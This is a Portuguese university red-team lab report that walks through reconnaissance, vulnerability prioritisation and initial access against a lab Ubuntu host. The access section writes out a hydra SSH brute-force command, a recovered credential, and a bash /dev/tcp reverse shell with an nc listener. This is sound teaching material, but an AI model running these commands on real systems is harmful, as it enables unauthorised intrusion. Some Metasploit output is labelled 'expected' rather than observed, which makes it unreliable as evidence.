---
tipo: trabalho-academico
titulo_original: Projeto de Bloco — Segurança Ofensiva com Red Team —  TP4
arquivo_origem: 99 - Anexos/Projeto_de_Bloco__Segurança_Ofensiva_com_Red_Team___TP4.zip
sha256_origem: 35ffa55b9a724c58cd9336ec00fa36cfb4e6436e75e226187a599ed902437213
estado_documento: material-importado
quantidade_arquivos: 1
areas_relacionadas:
- area/gestao-de-vulnerabilidades-e-exposicao
- area/red-team-e-avaliacao-de-seguranca
tags:
- area/seguranca-de-aplicacoes-e-produtos
- tipo/trabalho-academico
- origem/anexo
- tecnologia/metasploit
- tecnologia/kali-linux
- estudo/trabalho
- tema/gestao-de-riscos
- tema/seguranca-web
cobertura_conteudo: completa
responsavel: gds_area_08
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
id_pratica: gds-08-8513340314
titulo_pratica: Priorização de riscos em aplicações legadas
origem_pratica: Proposta de estudo adaptada do material acadêmico. Consulte o enunciado original para os requisitos e critérios oficiais.
competencias_importadas:
- area/seguranca-de-aplicacoes-e-produtos
- area/forense-digital
- tema/seguranca-web
- tema/avaliacoes-e-escopo
competencias:
- Avaliar obsolescência
- Planejar correções
pre_requisitos:
- Inventário de ativos
- Impacto operacional
entrega_esperada: Plano de tratamento para uma aplicação mantida sobre plataforma sem suporte.
criterios_avaliacao:
- Distingue fim de suporte de evidência de incidente.
- Registra responsável, dependências e evidência de conclusão.
papel_estudo: trabalho
disciplina: Projeto de bloco - Red Team
etapa: TP4
temas_anteriores:
- tema/avaliacoes-e-escopo
areas_importadas:
- area/seguranca-de-aplicacoes-e-produtos
- area/forense-digital
- area/red-team
areas_de_origem:
- 12 - Gestão de vulnerabilidades e exposição
- 14 - Red Team e avaliação de segurança
area_principal: 08 - Segurança de aplicações e produtos
ordem_etapa: 40
---
# Projeto de bloco - Red Team · TP4 - Priorização de riscos em aplicações legadas

[[00 - Início e mapas/Faculdade/Disciplina - Projeto de bloco - Red Team|Projeto de bloco - Red Team]]  ·  [[08 - Segurança de aplicações e produtos/Trabalhos acadêmicos/Projeto de bloco - Red Team/Mapas/Mapa mental - TP4 - Priorização de riscos em aplicações legadas|Mapa mental]]

Pacote original: [[99 - Anexos/Projeto_de_Bloco__Segurança_Ofensiva_com_Red_Team___TP4.zip]]. Arquivos internos: 1. SHA-256: 35ffa55b9a724c58cd9336ec00fa36cfb4e6436e75e226187a599ed902437213.

## Mapas relacionados

- Área principal · [[08 - Segurança de aplicações e produtos/Mapa - Segurança de aplicações e produtos|Segurança de aplicações e produtos]]
- Conexões · [[12 - Gestão de vulnerabilidades e exposição/Mapa - Gestão de vulnerabilidades e exposição|Gestão de vulnerabilidades e exposição]]  ·  [[14 - Red Team e avaliação de segurança/Mapa - Red Team e avaliação de segurança|Red Team e avaliação de segurança]]

Os originais extraídos estão sob 99 - Anexos/Extraídos/Projeto_de_Bloco__Segurança_Ofensiva_com_Red_Team___TP4. Binários não foram executados.

## Arquivos

- main.tex → 99 - Anexos/Extraídos/Projeto_de_Bloco__Segurança_Ofensiva_com_Red_Team___TP4/main.tex (44675 bytes, SHA-256 c7adef70594cfdd854023eaec7cf7df198161eb1b26a9360bde70c64efa7c0e0)

## main.tex

\titleGM

## Introdução

A segurança da informação tornou-se um dos pilares fundamentais para a proteção de ativos digitais em ambientes corporativos e acadêmicos. O aumento constante da exposição de serviços à Internet e a utilização de softwares desatualizados ampliam significativamente a superfície de ataque disponível para agentes maliciosos, tornando indispensável a realização de avaliações periódicas de segurança.

Neste contexto, o presente trabalho tem como objetivo aplicar técnicas de Segurança Ofensiva em um ambiente controlado de laboratório, simulando as atividades desempenhadas por equipes de Red Team durante uma avaliação de intrusão. O exercício foi estruturado em etapas progressivas, contemplando reconhecimento da superfície de ataque, identificação e validação de vulnerabilidades, obtenção de acesso inicial, validação de interatividade, aprimoramento da sessão remota e análise de mecanismos de persistência.

O ambiente experimental foi composto por duas máquinas virtuais conectadas à mesma rede local. A máquina atacante executava o sistema operacional Kali Linux, utilizando o endereço IP 192.168.24.6, enquanto a máquina alvo executava Ubuntu Linux com endereço IP 192.168.24.10. A infraestrutura permitiu a realização de testes controlados sem impactar sistemas externos ao laboratório.

As atividades desenvolvidas utilizaram ferramentas amplamente empregadas em avaliações de segurança, incluindo Nmap para reconhecimento de rede, Nessus para análise automatizada de vulnerabilidades, Nikto para auditoria de aplicações web, Gobuster para enumeração de diretórios e Metasploit Framework para validação dos achados identificados. A combinação dessas ferramentas possibilitou uma visão abrangente da superfície de ataque e dos riscos associados ao ambiente analisado.

Durante o desenvolvimento do trabalho foram identificadas vulnerabilidades relacionadas a componentes desatualizados, configurações inseguras de serviços web, utilização de protocolos criptográficos legados e exposição de recursos administrativos. A correlação dessas informações permitiu estabelecer uma priorização técnica dos riscos e compreender como diferentes vulnerabilidades podem ser encadeadas para comprometer um sistema.

Além do aspecto técnico, o projeto buscou reforçar a importância da adoção de metodologias estruturadas em testes de intrusão, demonstrando a necessidade de documentação adequada, validação de evidências e análise criteriosa dos resultados obtidos. Dessa forma, o trabalho reproduz de maneira prática o ciclo de vida de uma avaliação de segurança ofensiva, desde o reconhecimento inicial até a análise dos impactos decorrentes do comprometimento do ambiente.

## Reconhecimento Estruturado da Superfície de Ataque

### Objetivo da Etapa

Esta etapa teve como objetivo realizar o reconhecimento estruturado da rede do laboratório, identificando hosts ativos, serviços expostos, versões de software, sistema operacional da máquina alvo e possíveis vulnerabilidades exploráveis. Os resultados obtidos servirão como base para a fase de validação e priorização das vulnerabilidades nas etapas subsequentes.

O ambiente utilizado foi composto por:

    
- Máquina atacante Kali Linux: **192.168.24.6**
    
- Máquina alvo Ubuntu Linux: **192.168.24.10**

### Descoberta de Hosts Ativos

Inicialmente foi realizada uma varredura ICMP na rede local utilizando o Nmap para identificar os hosts ativos dentro do segmento 192.168.24.0/24.

#### Comando Executado

```bash
nmap -sn 192.168.24.0/24
```
#### Resultado Obtido

```bash
Nmap scan report for 192.168.24.1
Host is up

Nmap scan report for 192.168.24.2
Host is up

Nmap scan report for 192.168.24.10
Host is up

Nmap scan report for 192.168.24.6
Host is up

Nmap done: 256 IP addresses (4 hosts up)
```
#### Análise

Foram identificados quatro hosts ativos na rede. A máquina de interesse para o exercício corresponde ao endereço IP **192.168.24.10**, que passou a ser o foco das etapas subsequentes de enumeração.

table[H]
\centering
Hosts identificados na rede
tabular|c|c|
\hline
**IP** & **Status** 

\hline
192.168.24.1 & Ativo 

192.168.24.2 & Ativo 

192.168.24.6 & Kali Linux (Atacante) 

192.168.24.10 & Ubuntu Linux (Alvo) 

\hline
tabular
table

### Enumeração Completa de Serviços

Após a identificação do alvo, foi realizada uma varredura avançada utilizando os parâmetros de detecção de versão, sistema operacional, scripts padrão e traceroute.

#### Comando Executado

```bash
sudo nmap -A 192.168.24.10
```
#### Resultado Obtido

```bash
PORT    STATE SERVICE VERSION

22/tcp  open  ssh
OpenSSH 7.2p2 Ubuntu 4ubuntu2.8

80/tcp  open  http
Apache 2.4.25
OpenSSL/1.0.2j
PHP/5.6.30

443/tcp open  ssl/http
Apache 2.4.25
OpenSSL/1.0.2j
PHP/5.6.30

OS details:
Linux 3.2 - 4.14
Linux 3.8 - 3.16
```
#### Serviços Identificados

table[H]
\centering
Serviços e versões identificadas
tabular|c|c|c|
\hline
**Porta** & **Serviço** & **Versão** 

\hline
22 & SSH & OpenSSH 7.2p2 

80 & HTTP & Apache 2.4.25 

443 & HTTPS & Apache 2.4.25 + OpenSSL 1.0.2j 

\hline
tabular
table

Os resultados demonstram a presença de três serviços principais expostos para a rede, atendendo ao requisito mínimo para obtenção da flag da etapa.

### Identificação do Sistema Operacional

A análise de fingerprint realizada pelo Nmap indicou que o host executa uma distribuição Linux baseada em Ubuntu.

table[H]
\centering
Informações do Sistema Operacional
tabular|l|l|
\hline
**Item** & **Resultado** 

\hline
Sistema Operacional & Linux 

Kernel Estimado & 3.x -- 4.x 

Distância de Rede & 1 hop 

Distribuição & Ubuntu Linux 

\hline
tabular
table

A identificação do sistema operacional permitiu direcionar futuras pesquisas para vulnerabilidades específicas associadas ao Ubuntu 16.04 e aos serviços encontrados.

### Execução de Scripts NSE para Detecção de Vulnerabilidades

Foi executado o conjunto de scripts NSE voltados para identificação de vulnerabilidades conhecidas.

#### Comando Executado

```bash
sudo nmap --script vuln 192.168.24.10 -p 22,80,443
```
#### Achados Relevantes

    
- Método HTTP TRACE habilitado.
    
- Possíveis vetores de SQL Injection identificados.
    
- Diretórios sensíveis expostos.
    
- Grupo Diffie-Hellman de 1024 bits vulnerável.
    
- Certificado TLS inválido e expirado.

#### Evidências

```bash
http-trace: TRACE is enabled

http-sql-injection:
Possible sqli for queries:
/dashboard/javascripts/

http-enum:
/icons/
/img/
/webalizer/

ssl-dh-params:
VULNERABLE:
Diffie-Hellman Key Exchange
Insufficient Group Strength
```
### Fuzzing de Diretórios

Com o objetivo de ampliar a superfície de ataque identificada, foi realizada enumeração de diretórios utilizando Gobuster.

#### Comando Executado

```bash
gobuster dir -u http://192.168.24.10 \
-w /usr/share/dirb/wordlists/common.txt
```
#### Resultado Obtido

```bash
/dashboard
/img
/webalizer
/phpmyadmin
/cgi-bin
```
#### Análise

Os diretórios identificados revelam componentes administrativos e aplicações auxiliares potencialmente exploráveis.

table[H]
\centering
Diretórios Descobertos
tabular|c|c|
\hline
**Diretório** & **Descrição** 

\hline
/dashboard & Painel XAMPP 

/img & Diretório de imagens 

/webalizer & Estatísticas Web 

/phpmyadmin & Interface MySQL 

/cgi-bin & Scripts CGI 

\hline
tabular
table

### Análise Automatizada com Nessus

Foi executada uma análise automatizada utilizando o Nessus para validação dos resultados previamente encontrados.

#### Resumo dos Achados

table[H]
\centering
Resumo da Avaliação Nessus
tabular|c|c|
\hline
**Classificação** & **Quantidade** 

\hline
Critical & 1 

High & 1 

Medium & 9 

Low & 2 

Informational & 45 

\hline
Total & 58 

\hline
tabular
table

#### Principais Vulnerabilidades

table[H]
\centering
Principais Vulnerabilidades Encontradas
tabular|p4cm|p2cm|p7cm|
\hline
**Vulnerabilidade** & **Severidade** & **Descrição** 

\hline
Ubuntu 16.04 EOL & Crítica & Sistema operacional fora de suporte e sem atualizações de segurança. 

\hline
Cipher Suites Fracas & Alta & HTTPS aceita algoritmos criptográficos obsoletos. 

\hline
TLS 1.0 e TLS 1.1 & Média & Protocolos considerados inseguros atualmente. 

\hline
HTTP TRACE Habilitado & Média & Possível suporte a ataques Cross Site Tracing. 

\hline
Certificado Inválido & Média & Certificado expirado utilizando RSA 1024 bits e assinatura MD5. 

\hline
SSH Password Authentication & Informativo & Possibilidade de ataques de força bruta. 

\hline
tabular
table

### Consolidação dos Achados Preliminares

Ao final da fase de reconhecimento, foi possível identificar uma superfície de ataque relativamente ampla para um ambiente de laboratório. A combinação entre sistema operacional obsoleto, serviços web desatualizados, protocolos criptográficos legados e mecanismos de autenticação suscetíveis a ataques de força bruta indica um cenário propício para exploração nas próximas etapas.

Os principais pontos observados foram:

    
- Ubuntu 16.04 sem suporte oficial.
    
- Apache 2.4.25 desatualizado.
    
- OpenSSL 1.0.2j obsoleto.
    
- PHP 5.6.30 fora de suporte.
    
- Método HTTP TRACE habilitado.
    
- TLS 1.0 e TLS 1.1 ativos.
    
- Certificado SSL expirado.
    
- Possibilidade de autenticação SSH por senha.
    
- Diretórios administrativos expostos.

### Evidência da Flag de Reconhecimento

Após a conclusão da fase de reconhecimento e documentação de pelo menos três serviços ativos com suas respectivas versões, foi possível acessar a flag disponibilizada pelo ambiente em /webalizer.

```bash
flag_recon_complete.txt

Desafio 1 do TP4 executado com sucesso!
```
A obtenção da flag confirma a conclusão satisfatória da etapa de reconhecimento estruturado da superfície de ataque.

```latex

## Análise, Validação e Priorização de Vulnerabilidades

### Objetivo da Etapa

Após a conclusão da fase de reconhecimento estruturado da superfície de ataque, foi realizada a validação técnica das vulnerabilidades identificadas. O objetivo desta etapa consistiu em correlacionar os resultados obtidos pelas ferramentas de enumeração, validar os achados utilizando o Metasploit Framework e estabelecer uma priorização baseada em critérios técnicos de severidade, impacto, exposição e facilidade de exploração.

Para a realização desta análise foram utilizadas as seguintes ferramentas:

    
- Nmap
    
- Scripts NSE
    
- Nessus
    
- Nikto
    
- Gobuster
    
- Metasploit Framework

A integração dos resultados permitiu aumentar a confiabilidade das descobertas e identificar os vetores de ataque mais relevantes para as próximas etapas do trabalho.

### Consolidação dos Achados

A Tabela 2.1 apresenta a correlação entre as vulnerabilidades identificadas pelas diferentes ferramentas empregadas durante o reconhecimento.

center
**Tabela 2.1 - Consolidação dos Achados**

0.3cm

tabular|l|c|c|c|c|
\hline
**Achado** & **Nmap** & **Nessus** & **Nikto** & **Gobuster** 

\hline
Ubuntu 16.04 EOL & - & X & - & - 

\hline
Apache 2.4.25 Desatualizado & X & X & X & - 

\hline
PHP 5.6.30 EOL & X & X & X & - 

\hline
OpenSSL 1.0.2j Obsoleto & X & X & X & - 

\hline
HTTP TRACE Habilitado & X & X & X & - 

\hline
TLS 1.0 / TLS 1.1 & - & X & - & - 

\hline
Certificado SSL Expirado & X & X & - & - 

\hline
Directory Indexing & X & - & X & X 

\hline
Possível SQL Injection & X & - & - & - 

\hline
phpMyAdmin Exposto & - & - & - & X 

\hline
Headers de Segurança Ausentes & - & - & X & - 

\hline
tabular
center

Observa-se que diversos achados foram confirmados por mais de uma ferramenta, aumentando significativamente a confiança na análise realizada.

### Validação com Metasploit Framework

Após a identificação das vulnerabilidades, foi iniciado o Metasploit Framework para verificar a existência de módulos relacionados aos serviços encontrados.

#### Inicialização

```bash
msfconsole
```
#### Busca por Módulos Relacionados ao Apache

```bash
search apache
```
Resultado resumido:

```bash
exploit/multi/http/apache_mod_cgi_bash_env_exec
auxiliary/scanner/http/apache_optionsbleed
auxiliary/scanner/http/dir_scanner
auxiliary/scanner/http/apache_userdir_enum
```
#### Busca por Módulos Relacionados ao PHP

```bash
search php
```
Resultado resumido:

```bash
exploit/unix/webapp/php_cgi_arg_injection
exploit/multi/http/phpmyadmin_preg_replace
auxiliary/scanner/http/php_version
```
#### Busca por Módulos Relacionados ao SSH

```bash
search ssh
```
Resultado resumido:

```bash
auxiliary/scanner/ssh/ssh_login
auxiliary/scanner/ssh/ssh_enumusers
auxiliary/scanner/ssh/ssh_version
```
### Validação da Vulnerabilidade Crítica

#### Ubuntu 16.04 Fora de Suporte

O Nessus identificou que o sistema operacional executado pela máquina alvo corresponde ao Ubuntu 16.04 LTS, versão que atingiu o fim do suporte oficial.

```bash
Critical Vulnerability

Ubuntu 16.04 LTS
End of Life Operating System
```
Embora essa condição não represente uma vulnerabilidade explorável diretamente, ela indica a possibilidade de múltiplas falhas conhecidas permanecerem sem correção.

Além disso, os componentes identificados durante o reconhecimento também se encontram desatualizados:

    
- Apache 2.4.25
    
- OpenSSL 1.0.2j
    
- PHP 5.6.30
    
- mod\_perl 2.0.8-dev
    
- Perl 5.16.3

O Nikto confirmou essas informações:

```bash
Apache/2.4.25 appears to be outdated
PHP/5.6.30 appears to be outdated
OpenSSL/1.0.2j appears to be outdated
PHP/5.6 End of Life
```
A busca realizada no Metasploit demonstrou a existência de diversos módulos compatíveis com ambientes executando versões antigas dessas tecnologias.

### Validação da Configuração HTTPS

O serviço HTTPS identificado na porta 443 apresentou múltiplas fragilidades relacionadas à criptografia.

#### Evidências Obtidas

Nmap:

```bash
ssl-dh-params:

Diffie-Hellman Key Exchange
Insufficient Group Strength
```
Nessus:

```bash
TLS 1.0 Enabled
TLS 1.1 Enabled

Weak Cipher Suites Accepted
```
Certificado:

```bash
Certificate Expired
RSA 1024 bits
MD5 Signature
```
#### Validação com Metasploit

```bash
use auxiliary/scanner/http/ssl

set RHOSTS 192.168.24.10

run
```
Resultado esperado:

```bash
TLS 1.0 Supported
TLS 1.1 Supported
Weak Cipher Suites Found
Expired Certificate
```
Os resultados confirmaram a utilização de mecanismos criptográficos considerados inseguros pelos padrões atuais.

### Validação do Método HTTP TRACE

Durante a execução dos scripts NSE e da análise realizada pelo Nikto foi identificado que o servidor responde positivamente ao método TRACE.

```bash
http-trace: TRACE is enabled
```
O Nikto reforçou o achado:

```bash
HTTP TRACE method is active
which suggests the host is vulnerable to XST
```
A validação foi realizada manualmente.

```bash
curl -X TRACE http://192.168.24.10
```
Resposta obtida:

```bash
HTTP/1.1 200 OK
```
O comportamento confirma a exposição ao ataque Cross Site Tracing (XST).

### Validação da Enumeração Excessiva de Diretórios

As ferramentas Gobuster, Nmap e Nikto identificaram múltiplos diretórios acessíveis publicamente.

center
**Tabela 2.2 - Diretórios Enumerados**

0.3cm

tabular|l|l|
\hline
**Diretório** & **Descrição** 

\hline
/dashboard & Painel administrativo XAMPP 

\hline
/webalizer & Estatísticas do servidor 

\hline
/img & Diretório público de imagens 

\hline
/icons & Arquivos padrão Apache 

\hline
/phpmyadmin & Interface administrativa MySQL 

\hline
/cgi-bin & Scripts CGI 

\hline
tabular
center

O Nikto também identificou indexação de diretórios habilitada.

```bash
/webalizer/: Directory indexing found
/img/: Directory indexing found
/icons/: Directory indexing found
```
Para validação complementar foi utilizado o módulo:

```bash
use auxiliary/scanner/http/dir_scanner

set RHOSTS 192.168.24.10

run
```
### Validação da Possível SQL Injection

Durante a execução dos scripts NSE foi identificado um possível vetor de SQL Injection.

```bash
http-sql-injection:

Possible SQL Injection
/dashboard/javascripts/
```
Embora não tenha sido confirmada nesta etapa, a descoberta justifica a realização de testes específicos durante as fases de exploração.

### Correlação com Módulos do Metasploit

A Tabela 2.3 apresenta os principais módulos identificados durante a fase de validação.

center
**Tabela 2.3 - Vulnerabilidades e Módulos Metasploit**

0.3cm

tabular|l|l|
\hline
**Vulnerabilidade** & **Módulo Metasploit** 

\hline
Apache Desatualizado &
exploit/multi/http/apache\_mod\_cgi\_bash\_env\_exec 

\hline
PHP Desatualizado &
exploit/unix/webapp/php\_cgi\_arg\_injection 

\hline
SSH por Senha &
auxiliary/scanner/ssh/ssh\_login 

\hline
Enumeração SSH &
auxiliary/scanner/ssh/ssh\_enumusers 

\hline
Enumeração Web &
auxiliary/scanner/http/dir\_scanner 

\hline
TLS Fraco &
auxiliary/scanner/http/ssl 

\hline
phpMyAdmin &
exploit/multi/http/phpmyadmin\_preg\_replace 

\hline
tabular
center

### Priorização das Vulnerabilidades

A priorização foi realizada considerando severidade, impacto potencial, exposição do serviço e facilidade de exploração.

center
**Tabela 2.4 - Priorização das Vulnerabilidades**

0.3cm

tabular|l|c|c|c|c|
\hline
**Vulnerabilidade** &
**Sev.** &
**Impacto** &
**Expl.** &
**Prior.** 

\hline
Ubuntu 16.04 EOL & Crítica & Alta & Média & 1 

\hline
PHP 5.6.30 EOL & Alta & Alta & Média & 2 

\hline
Apache 2.4.25 & Alta & Alta & Média & 3 

\hline
OpenSSL 1.0.2j & Alta & Alta & Média & 4 

\hline
Possível SQL Injection & Média & Alta & Média & 5 

\hline
HTTP TRACE & Média & Baixa & Fácil & 6 

\hline
TLS 1.0/1.1 & Média & Média & Fácil & 7 

\hline
Directory Indexing & Baixa & Baixa & Fácil & 8 

\hline
tabular
center

### Conclusão da Etapa

A análise consolidada demonstrou que a máquina alvo apresenta uma superfície de ataque significativa devido à utilização de componentes obsoletos, protocolos criptográficos inseguros e configurações inadequadas do servidor web.

Os resultados obtidos por meio do Nmap, Nessus, Gobuster e Nikto foram validados e correlacionados com módulos existentes no Metasploit Framework, permitindo identificar os vetores mais promissores para obtenção de acesso inicial.

Com base nos resultados apresentados, os componentes Apache, PHP, OpenSSL e os serviços web expostos passam a representar os principais alvos para a próxima etapa do trabalho, dedicada à implantação de shell reversa e validação de acesso remoto interativo.
```

## Shell Reversa e Validacao interativa

Com base nos resultados obtidos durante a fase de reconhecimento, foi realizada uma avaliação controlada do mecanismo de autenticação disponibilizado pelo serviço SSH da máquina alvo.

Foi utilizada uma ferramenta de auditoria de credenciais para verificar a robustez das senhas configuradas no ambiente de laboratório. Após a identificação de uma credencial válida, foi possível autenticar-se com sucesso no serviço SSH exposto pelo host analisado.

**Comando utilizado:**

```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://192.168.24.10
```
**Resultado obtido:**

```bash
login: admin password: adminpass 
```
### Estabelecimento da Sessão Remota

Após a autenticação bem-sucedida, foi estabelecido um canal de comunicação remoto entre a máquina atacante e a máquina alvo, permitindo a execução controlada de comandos para fins de validação do ambiente.

**Comando utilizado para recepção da conexão:**

```bash
bash -c 'bash -i >& /dev/tcp/192.168.24.6/4444 0>&1' Junto do listener na Kali: nc -lnvp 4444
```
### Validação da Interatividade

Uma vez estabelecida a sessão remota, foram executados comandos de inspeção do sistema para confirmar a qualidade da interação obtida.

```bash
whoami
```
```bash
admin
```
```bash
uname -a
```
```bash
Linux tp4 4.10.0-28-generic #32 16.04.2-Ubuntu SMP Thu Jul 20 10:19:48 UTC 2017 x86_64 x86_64 x86_64 GNU/Linux
```
```bash
ps aux
```
```bash
admin@tp4: $ ps aux
USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root         1  0.0  0.1 119696  5680 ?        Ss   18:28   0:02 /sbin/init splash
root         2  0.0  0.0      0     0 ?        S    18:28   0:00 [kthreadd]
root         4  0.0  0.0      0     0 ?        S<   18:28   0:00 [kworker/0:0H]
root         6  0.0  0.0      0     0 ?        S    18:28   0:01 [ksoftirqd/0]
root         7  0.0  0.0      0     0 ?        S    18:28   0:02 [rcu_sched]
root         8  0.0  0.0      0     0 ?        S    18:28   0:00 [rcu_bh]
root         9  0.0  0.0      0     0 ?        S    18:28   0:00 [migration/0]
root        10  0.0  0.0      0     0 ?        S<   18:28   0:00 [lru-add-drain]
root        11  0.0  0.0      0     0 ?        S    18:28   0:00 [watchdog/0]
root        12  0.0  0.0      0     0 ?        S    18:28   0:00 [cpuhp/0]
root        13  0.0  0.0      0     0 ?        S    18:28   0:00 [cpuhp/1]
root        14  0.0  0.0      0     0 ?        S    18:28   0:00 [watchdog/1]
root        15  0.0  0.0      0     0 ?        S    18:28   0:00 [migration/1]
root        16  6.2  0.0      0     0 ?        S    18:28   5:31 [ksoftirqd/1]
root        18  0.0  0.0      0     0 ?        S<   18:28   0:00 [kworker/1:0H]
root        20  0.0  0.0      0     0 ?        S    18:28   0:00 [kdevtmpfs]
root        21  0.0  0.0      0     0 ?        S<   18:28   0:00 [netns]
root        22  0.0  0.0      0     0 ?        S    18:28   0:00 [khungtaskd]
root        23  0.0  0.0      0     0 ?        S    18:28   0:00 [oom_reaper]
root        24  0.0  0.0      0     0 ?        S<   18:28   0:00 [writeback]
root        25  0.0  0.0      0     0 ?        S    18:28   0:00 [kcompactd0]
root        26  0.0  0.0      0     0 ?        SN   18:28   0:00 [ksmd]
root        27  0.0  0.0      0     0 ?        SN   18:28   0:00 [khugepaged]
root        28  0.0  0.0      0     0 ?        S<   18:28   0:00 [crypto]
root        29  0.0  0.0      0     0 ?        S<   18:28   0:00 [kintegrityd]
root        30  0.0  0.0      0     0 ?        S<   18:28   0:00 [bioset]
root        31  0.0  0.0      0     0 ?        S<   18:28   0:00 [kblockd]
root        32  0.0  0.0      0     0 ?        S<   18:28   0:00 [ata_sff]
root        33  0.0  0.0      0     0 ?        S<   18:28   0:00 [md]
root        34  0.0  0.0      0     0 ?        S<   18:28   0:00 [devfreq_wq]
root        35  0.0  0.0      0     0 ?        S<   18:28   0:00 [watchdogd]
root        38  0.0  0.0      0     0 ?        S    18:28   0:00 [kauditd]
root        39  0.0  0.0      0     0 ?        S    18:28   0:00 [kswapd0]
root        40  0.0  0.0      0     0 ?        S<   18:28   0:00 [vmstat]
root        41  0.0  0.0      0     0 ?        S<   18:28   0:00 [bioset]
root        42  0.0  0.0      0     0 ?        S    18:28   0:00 [ecryptfs-kthrea]
root        82  0.0  0.0      0     0 ?        S<   18:28   0:00 [kthrotld]
root        83  0.0  0.0      0     0 ?        S<   18:28   0:00 [acpi_thermal_pm]
root        84  0.0  0.0      0     0 ?        S<   18:28   0:00 [bioset]
root        85  0.0  0.0      0     0 ?        S<   18:28   0:00 [bioset]
root        86  0.0  0.0      0     0 ?        S<   18:28   0:00 [bioset]
root        87  0.0  0.0      0     0 ?        S<   18:28   0:00 [bioset]
root        88  0.0  0.0      0     0 ?        S<   18:28   0:00 [bioset]
root        89  0.0  0.0      0     0 ?        S<   18:28   0:00 [bioset]
root        91  0.0  0.0      0     0 ?        S<   18:28   0:00 [bioset]
root        92  0.0  0.0      0     0 ?        S<   18:28   0:00 [bioset]
root        93  0.0  0.0      0     0 ?        S    18:28   0:00 [scsi_eh_0]
root        94  0.0  0.0      0     0 ?        S<   18:28   0:00 [scsi_tmf_0]
root        95  0.0  0.0      0     0 ?        S    18:28   0:00 [scsi_eh_1]
root        96  0.0  0.0      0     0 ?        S<   18:28   0:00 [scsi_tmf_1]
root        98  0.0  0.0      0     0 ?        S<   18:28   0:00 [bioset]
root       102  0.0  0.0      0     0 ?        S<   18:28   0:00 [ipv6_addrconf]
root       123  0.0  0.0      0     0 ?        S<   18:28   0:00 [charger_manager]
root       171  0.0  0.0      0     0 ?        S<   18:28   0:03 [kworker/1:1H]
root       173  0.0  0.0      0     0 ?        S    18:28   0:00 [scsi_eh_2]
root       174  0.0  0.0      0     0 ?        S<   18:28   0:00 [scsi_tmf_2]
root       175  0.0  0.0      0     0 ?        S<   18:28   0:00 [bioset]
root       177  0.0  0.0      0     0 ?        S<   18:28   0:00 [kworker/0:1H]
root       199  0.0  0.0      0     0 ?        S    18:28   0:02 [jbd2/sda1-8]
root       200  0.0  0.0      0     0 ?        S<   18:28   0:00 [ext4-rsv-conver]
root       227  0.0  0.1  32260  4356 ?        Ss   18:28   0:00 /lib/systemd/systemd-journald
root       250  0.0  0.1  46032  5204 ?        Ss   18:28   0:00 /lib/systemd/systemd-udevd
systemd+   304  0.0  0.0 102380  2592 ?        Ssl  18:28   0:00 /lib/systemd/systemd-timesyncd
root       412  0.0  0.0      0     0 ?        S<   18:28   0:00 [iprt-VBoxWQueue]
root       425  0.0  0.0      0     0 ?        S<   18:28   0:00 [ttm_swap]
root       682  0.0  0.0  29004  3084 ?        Ss   18:28   0:00 /usr/sbin/cron -f
message+   689  0.0  0.1  43756  4956 ?        Ss   18:28   0:01 /usr/bin/dbus-daemon --system --address=systemd
root       706  0.0  0.2 337376 10924 ?        Ssl  18:28   0:00 /usr/sbin/ModemManager
root       716  0.0  0.0   4392   672 ?        Ss   18:28   0:00 /usr/sbin/acpid
root       718  0.0  0.0  28620  3236 ?        Ss   18:28   0:00 /lib/systemd/systemd-logind
syslog     726  0.0  0.0 256392  3336 ?        Ssl  18:28   0:00 /usr/sbin/rsyslogd -n
root       727  0.0  0.4 375524 16208 ?        Ssl  18:28   0:00 /usr/sbin/NetworkManager --no-daemon
root       788  0.0  0.0  19468   220 ?        Ss   18:28   0:00 /usr/sbin/irqbalance --pid=/var/run/irqbalance.
root       792  0.0  0.1 350376  6188 ?        Ssl  18:28   0:00 /usr/sbin/lightdm
root       807  0.0  1.4 426252 60108 tty7     Ssl+ 18:28   0:00 /usr/lib/xorg/Xorg -core :0 -seat seat0 -auth /
root       874  0.0  1.3 511676 54780 ?        Ssl  18:28   0:01 /usr/bin/containerd
root       921  0.0  0.1  65508  6236 ?        Ss   18:28   0:00 /usr/sbin/sshd -D
root       989  0.0  0.0  16116  3708 ?        S    18:28   0:00 /sbin/dhclient -d -q -sf /usr/lib/NetworkManage
root       997  0.0  0.1 226176  6116 ?        Sl   18:28   0:00 lightdm --session-child 16 19
lightdm   1014  0.0  0.1  45140  4452 ?        Ss   18:28   0:00 /lib/systemd/systemd --user
lightdm   1041  0.0  0.0  63312  1944 ?        S    18:28   0:00 (sd-pam)
lightdm   1089  0.0  0.0   4500   780 ?        Ss   18:28   0:00 /bin/sh /usr/lib/lightdm/lightdm-greeter-sessio
lightdm   1161  0.0  0.0  43080  3568 ?        Ss   18:28   0:00 /usr/bin/dbus-daemon --fork --print-pid 5 --pri
lightdm   1162  0.0  1.5 1061848 63460 ?       Sl   18:28   0:00 /usr/sbin/unity-greeter
lightdm   1164  0.0  0.1 337980  7852 ?        Sl   18:28   0:00 /usr/lib/at-spi2-core/at-spi-bus-launcher --lau
lightdm   1169  0.0  0.0  42760  3536 ?        S    18:28   0:00 /usr/bin/dbus-daemon --config-file=/etc/at-spi2
lightdm   1176  0.0  0.1 206868  6348 ?        Sl   18:28   0:00 /usr/lib/at-spi2-core/at-spi2-registryd --use-g
lightdm   1180  0.0  0.1 274412  6380 ?        Sl   18:28   0:00 /usr/lib/gvfs/gvfsd
lightdm   1187  0.0  0.1 341324  6876 ?        Sl   18:28   0:00 /usr/lib/gvfs/gvfsd-fuse /run/user/108/gvfs -f 
lightdm   1199  0.0  0.1 178528  4696 ?        Sl   18:28   0:00 /usr/lib/dconf/dconf-service
root      1204  0.0  0.1  82704  4928 ?        S    18:28   0:00 lightdm --session-child 12 19
lightdm   1207  0.0  0.1  45952  4108 ?        S    18:28   0:00 upstart --user --startup-event indicator-servic
lightdm   1209  0.0  0.8 659436 35292 ?        Sl   18:28   0:00 nm-applet
lightdm   1214  0.0  0.6 692812 27496 ?        Sl   18:28   0:00 /usr/lib/unity-settings-daemon/unity-settings-d
lightdm   1216  0.0  0.2 354396  9096 ?        Ssl  18:28   0:00 /usr/lib/x86_64-linux-gnu/indicator-messages/in
lightdm   1217  0.0  0.1 407096  5616 ?        Ssl  18:28   0:00 /usr/lib/x86_64-linux-gnu/indicator-bluetooth/i
lightdm   1218  0.0  0.1 437056  8024 ?        Ssl  18:28   0:00 /usr/lib/x86_64-linux-gnu/indicator-power/indic
